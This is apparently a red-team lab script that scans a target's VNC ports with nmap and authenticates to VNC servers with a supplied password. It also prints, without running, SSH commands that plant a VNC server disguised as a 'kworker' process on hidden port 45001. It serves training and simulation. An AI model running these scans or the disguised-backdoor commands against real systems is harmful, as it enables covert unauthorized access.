#!/usr/bin/env python3
"""
attack_chain.py — Red Team kill chain simulation against the Ubuntu target.

Simulates the attacker's perspective end to end:
  PHASE 1: RECON            — nmap the VNC ports (5900, 5901, 45001)
  PHASE 2: PAYLOAD DELIVERY — simulated drop of a disguised VNC (prints commands only)
  PHASE 3: VERIFICATION     — nmap 45001 to confirm the hidden port is open
  PHASE 4: ENGAGEMENT       — RFB handshake + credentialed auth on 5901 and 45001

Phase 2 is a SIMULATION: it prints the commands an attacker would run; it does
not execute them. Pure Python stdlib (subprocess, time, os, sys).

Usage: python3 attack_chain.py <target_ip> [password]
"""
import os
import re
import sys
import time
import subprocess

DEFAULT_PASSWORD = "labpass1"
PW_FILE = "/tmp/vncpass_test"

RED = "\033[91m"
RESET = "\033[0m"
VEIL_BANNER = r"""__      ________ _____ _
\ \    / /  ____|_   _| |
 \ \  / /| |__    | | | |
  \ \/ / |  __|   | | | |
   \  /  | |____ _| |_| |____
    \/   |______|_____|______|"""


def banner(phase):
    print()
    print("=" * 62)
    print(f"[{phase}]")
    print("=" * 62)


def run(cmd, timeout=30):
    print(f"$ {' '.join(cmd)}")
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except FileNotFoundError:
        print(f"  [ERROR] command not found: {cmd[0]}")
        return 127, ""
    except subprocess.TimeoutExpired:
        print(f"  [ERROR] timed out: {cmd[0]}")
        return 124, ""
    if p.stdout:
        print(p.stdout.rstrip())
    if p.stderr:
        print(p.stderr.rstrip())
    return p.returncode, p.stdout


def port_state(nmap_stdout, port):
    m = re.search(rf"^{port}/tcp\s+(\S+)", nmap_stdout, re.M)
    return (m.group(1) if m else "unknown").upper()


def main():
    if len(sys.argv) < 2:
        print("Usage: python3 attack_chain.py <target_ip> [password]")
        sys.exit(1)

    target = sys.argv[1]
    password = sys.argv[2] if len(sys.argv) > 2 else DEFAULT_PASSWORD

    print(RED + VEIL_BANNER + RESET)
    print(RED + "[!] INITIATING RED TEAM ATTACK CHAIN..." + RESET)
    print()

    script_dir = os.path.dirname(os.path.abspath(__file__))
    probe = os.path.join(script_dir, "rfb_probe.py")
    auth = os.path.join(script_dir, "rfb_auth.py")
    for f in (probe, auth):
        if not os.path.exists(f):
            print(f"[ERROR] missing helper script: {f}")
            sys.exit(1)

    # ---- PHASE 1: RECON ----
    banner("PHASE 1: RECON")
    print(f"Recon: scanning {target} for VNC ports (5900, 5901, 45001)")
    _, out = run(["nmap", "-p", "5900,5901,45001", target])
    print(f"\n  [45001] hidden port state BEFORE payload: {port_state(out, '45001')}")

    # ---- PHASE 2: PAYLOAD DELIVERY (simulated) ----
    banner("PHASE 2: PAYLOAD DELIVERY")
    print("Simulated payload drop. The attacker would run (via SSH):")
    print()
    print(f'  ssh user@{target} "cp /usr/bin/Xtigervnc /usr/local/bin/kworker"')
    print(f'  ssh user@{target} "/usr/local/bin/kworker :5 -geometry 1024x768 '
          f'-depth 24 -localhost=0 -rfbport 45001 '
          f'-rfbauth ~/.config/tigervnc/passwd &"')
    print()
    print("Deploying payload...", flush=True)
    time.sleep(2)
    print("Payload deployed: disguised VNC 'kworker' now listening on 45001.")

    # ---- PHASE 3: VERIFICATION ----
    banner("PHASE 3: VERIFICATION")
    print(f"Verifying the hidden port is now open on {target}")
    _, out = run(["nmap", "-p", "45001", target])
    print(f"\n  [45001] hidden port state AFTER payload: {port_state(out, '45001')}")

    # ---- PHASE 4: ENGAGEMENT ----
    banner("PHASE 4: ENGAGEMENT")
    print("Engaging both VNC servers with the captured credentials.")

    need_delete = False
    if not os.path.exists(PW_FILE):
        with open(PW_FILE, "w") as f:
            f.write(password)
        os.chmod(PW_FILE, 0o600)
        need_delete = True

    try:
        print("\n--- RFB handshake (protocol banner) ---")
        run(["python3", probe, target, "5901"])
        run(["python3", probe, target, "45001"])
        print("\n--- Credentialed authentication (same password) ---")
        run(["python3", auth, target, "5901", PW_FILE])
        run(["python3", auth, target, "45001", PW_FILE])
    finally:
        if need_delete and os.path.exists(PW_FILE):
            os.remove(PW_FILE)
            print(f"\n[cleanup] removed {PW_FILE}")

    banner("KILL CHAIN COMPLETE")


if __name__ == "__main__":
    main()
